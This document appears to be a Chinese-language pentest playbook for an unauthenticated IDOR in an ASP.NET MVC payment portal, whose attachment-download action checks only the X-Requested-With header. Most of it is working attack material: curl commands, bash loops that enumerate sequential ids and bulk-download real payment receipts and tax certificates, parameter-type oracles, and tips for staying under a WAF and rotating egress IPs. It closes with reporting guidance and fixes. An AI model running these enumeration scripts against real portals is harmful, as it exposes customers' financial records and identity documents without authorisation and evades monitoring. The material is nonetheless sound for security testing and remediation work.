# ASP.NET MVC 收款门户 /Pago/DescargarAdjunto 未认证任意附件下载（IDOR）

## 适用面
ASP.NET MVC（含旧版 WebForms 风格路由）的收款 / 缴费 / 支付回跳门户，存在形如：

    GET /Pago/DescargarAdjunto?id=<Int64>

的附件下载 action。漏洞根因不是"忘了加 [Authorize]"，而是 action 里唯一的判断是：

    if (!Request.IsAjaxRequest()) return RedirectToAction("Error");

即**只校验 X-Requested-With: XMLHttpRequest**，把"是不是 AJAX"当成了"是不是自己人"，
之后直接按 id 从存储里取文件返回，没有任何认证 / 授权 / 附件归属（owner）校验。
自增主键导致可全量遍历。

## 前置条件
- 入口匿名可达，无需账号、Token、Cookie、会话。
- 请求头必须带 `X-Requested-With: XMLHttpRequest`；不带会被 302 到 /Error。
- 本机若走代理，curl 加 `--noproxy '*'`，否则可能拿到代理错误页造成误判。
- 枚举前先确认参数类型（见步骤 2），避免在错误 id 空间里空跑。
- 统一用 GET；HEAD 可能不返回正文，造成"不存在"的误判。
- 限速：实测 3s/请求即可稳定，无 WAF 拦截。

## 步骤 1 — 单发验证

    curl -sS --noproxy '*' \
      -H 'X-Requested-With: XMLHttpRequest' \
      -H 'Accept: */*' \
      -o out_id1.bin -D hdr_id1.txt \
      -w '%{http_code} %{size_download} %{content_type}\n' \
      "https://<HOST>/Pago/DescargarAdjunto?id=1"

判读：
- `200` + `size_download` 较大 + 文件头 `%PDF-` / `PK\x03\x04` / `\xff\xd8\xff`(JPEG) → 拿到文件。
- **不要信 Content-Type**：该实现常统一回 `text/html`，要结合 `Content-Disposition`、文件魔数、
  pypdf/pdftotext 提取的正文判断真实类型。
- 用 `pdftotext out_id1.bin -` 或 pypdf 提取正文，确认是真实业务附件
  （付款回执 / 扣缴证明 / 转账明细 / 合同扫描件），而不是公开模板或示例文件。

## 步骤 2 — 三个 oracle 确认攻击面

    # a) 不存在的 id
    curl -sS --noproxy '*' -i -H 'X-Requested-With: XMLHttpRequest' \
      "https://<HOST>/Pago/DescargarAdjunto?id=99999"
    # → HTTP/1.1 401 Unauthorized  Content-Length: 1293
    #   401 - Unauthorized: Access is denied due to invalid credentials.

    # b) 缺参（探 action 签名）
    curl -sS --noproxy '*' -H 'X-Requested-With: XMLHttpRequest' \
      "https://<HOST>/Pago/DescargarAdjunto"
    # → 200 application/json，例如：
    # {"message":"El diccionario de parámetros contiene una entrada NULL para el parámetro
    #  'id' del tipo que no acepta valores NULL 'System.Int64' del método
    #  'System.Web.Mvc.ActionResult DescargarAdjunto(Int64)'
    #  en 'Reca.Web.Controllers.PagoController'..."}

    # c) 类型/绑定确认
    curl -sS "…/DescargarAdjunto?id=abc"   # 字节与 b) 完全相同
    curl -sS "…/DescargarAdjunto?id=1.0"   # 同一 JSON 报错 ⇒ Int64，非 double/string
    curl -sS "…/DescargarAdjunto?id=%31"   # 与 id=1 响应相同 ⇒ URL 解码后按 Int64 绑定

由 b) 可以确定三件事，足以指导枚举：
1. 参数只有一个 `Int64 id`，没有 `ownerid` / `token` / `sign` 等校验参数；
2. 控制器/action 全名（可用于判断同族实现）；
3. 报错原文直接回显 → 稳定的存在性/类型 oracle。

## 步骤 3 — 先稀疏采样定位 id 空间，再小范围补全

不要上来就 `seq 1 100000`。实测 35 个 id / 39 次请求即可把有效区间锁死：

    for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 \
             22 25 30 35 40 45 50 60 70 80 90 100 200 500 1000; do
      curl -sS --noproxy '*' -H 'X-Requested-With: XMLHttpRequest' -o /dev/null \
        -w "$i %{http_code} %{size_download}\n" \
        "https://<HOST>/Pago/DescargarAdjunto?id=$i"
      sleep 3
    done | tee sparse.log

判读：
- `200` 且 size 明显 >10B → 命中附件；
- `200` 且 size 约 10B、无 Content-Disposition → 空记录，不计入；
- `401`（约 1293B）→ 不存在；
- 找到最大有效 id 后，只对区间内补全，避免打爆日志与 WAF。

    # 只对命中的 id 取正文分类，并按 sha256 去重（同一文件可能挂多条记录）
    awk '$2==200 && $3>100 {print $1}' sparse.log | while read id; do
      curl -sS --noproxy '*' -H 'X-Requested-With: XMLHttpRequest' \
        -D "h_$id.hdr" -o "b_$id.bin" "https://<HOST>/Pago/DescargarAdjunto?id=$id"
      grep -i 'content-disposition' "h_$id.hdr"
      head -c 512 "b_$id.bin" | sha256sum
      file "b_$id.bin"
      sleep 3
    done

id 空间非从 1 起时，按大区间稀疏采样（每 5000 一个）先定位真实区间，再密集枚举。

## 判据汇总

| 响应 | 含义 |
|---|---|
| 200 + 文件魔数 + 业务正文 | **漏洞成立**（匿名拿到真实附件） |
| 401 + "Access is denied due to invalid credentials" | id 不存在（**不是**鉴权生效，别误判为安全） |
| 200 + JSON "…DescargarAdjunto(Int64)…" | 缺参/非整数/浮点报错回显，确认单 Int64 参数 |
| 302 → /Error | 没带 X-Requested-With，或该实例另有前置校验 |
| 200 + 约 10B 空响应 | 记录存在但无附件，不算命中 |
| 200 + Content-Type: text/html 但魔数为 PDF/JPEG | 正常现象，Content-Type 不可信 |
| 500 / 404 | 等价于不存在，继续 |

## 关键增强判据：文件名矩阵 + 字节稳定性（2026-11-14 补充实测）

同一接口用 `-D` 收头、只读前 512B，可以同时拿到三件事，用来证明"真的逐份取件"而不是兜底页：

1. **逐 id 文件名不同**：`Content-Disposition: attachment; filename=…` 在 1..16 区间内
   出现 `<企业名>_RET_GANANCIAS_<编号>_<日期>.pdf`、`<企业名>.pdf`、`Pago <企业名>.pdf`、
   `Pago.pdf`、`Pago.jpeg`、`PrimerPago_<户名>.pdf`、`recibo_octubre_2020.pdf`、
   `canje_voucher_<商户>.pdf`、`LIQUIDACION <期次>-1.pdf` 等十余种不同取值
   → 每个 id 指向不同主体/不同业务，是批量取件而非单份泄露。
2. **魔数与字节数匹配**：pdf 族首字节 `%PDF-1.3/1.4/1.7`，id=5 为 `FF D8 FF E0 … JFIF`
   但 `Content-Type` 仍是 `text/html`；id=16 整份 444236 字节（结算单）。
3. **重复请求逐位一致**：同一 id 发两次，filename 与首 512B sha256 完全相同
   （本靶 id=1 首 512B sha256 稳定、id=16 同）
   → id→文件是固定映射，不是随机/时间相关，证明可稳定批量下载。

写报告时用"文件名矩阵 + 首 512B sha256 + 字节数"三列做证据表，客户/企业名一律脱敏成
`<企业名>`/`<户名>`；这条证据链比单份 PDF 正文更能说明"可枚举、可批量、可复现"。

## 影响面清点方法（写报告用）
- 先给出**边界**：最小/最大有效 id，以及 "≥N 全部 401" 的对照证据。
- 再给出**量级**：命中数 / 空响应数 / sha256 去重后的真实文档数，明确标注"抽样估算，非精确计数"。
- 再给出**类型覆盖**：把样本按业务类别归类（付款回执、扣缴证明、银行转账明细、结算单、合同/扫描件/图片），
  每类只记结构与厂商指纹，**PII 与客户名全部脱敏**。
- 定级：跨主体（个人客户 / 企业客户互相可读）泄露真实付款凭证与身份影像时，属高敏 PII + 财务数据 → critical/high。
- 若附件中含可执行/可导入文件（xlsx/csv/xml），评估是否被下游系统直接消费（供应链面）。

## 失败常见原因
1. **漏带 `X-Requested-With: XMLHttpRequest`** —— 最常见，现象是全部 302 /Error，
   容易被误判成"有鉴权"。
2. 本机代理劫持 → 假 200/假错误页；加 `--noproxy '*'`。
3. 用 HEAD 探测 → 某些实现 HEAD 不返回正文，误判不存在；统一用 GET。
4. 只看 Content-Type 判文件类型 → 该实现常统一回 `text/html`，应看
   `Content-Disposition` / 文件魔数 / 正文实际内容。
5. 高并发触发前置 WAF（403/429）→ 降到 ≤1 req/s，必要时轮换出口 IP。
6. 漏看 id 与文件的分离关系 → 多条 id 可能 md5/sha256 相同，先算摘要再报数量。
7. 拿 `id=%31`、`id=+1`、`id=1.0` 当"绕过" → 服务端解码后仍按 Int64 绑定，等同原 id；
   反过来，`id=1.0` 的 JSON 报错正好用来确认参数类型。
8. 换了实例后 action 名不同（`DownloadAttachment` / `GetAttachment` / `GetFile`），
   但"只校验 AJAX 头 + Int64 id"这一根因常同族复现，按同样三步验证即可。

## 修复要点（交付用）
- action 上加 `[Authorize]` 并做附件归属校验（当前用户/租户 ↔ 附件记录）；
- 不要用 `Request.IsAjaxRequest()` 充当安全边界；
- 生产环境关闭详细异常回显（customErrors/RemoteOnly）；
- id 改为不可枚举标识（GUID/带签名 token），并对下载做审计与限速。

## 原始产物
- 2026-11-08 / i6304（首验）
- 2026-11-09 / i6348b（判据全复现 + 受影响面清点）
- 2026-11-14 / i57564（finding_id=1582：id→filename 矩阵、首 512B sha256 稳定性、%31 与 1.0 绑定 oracle）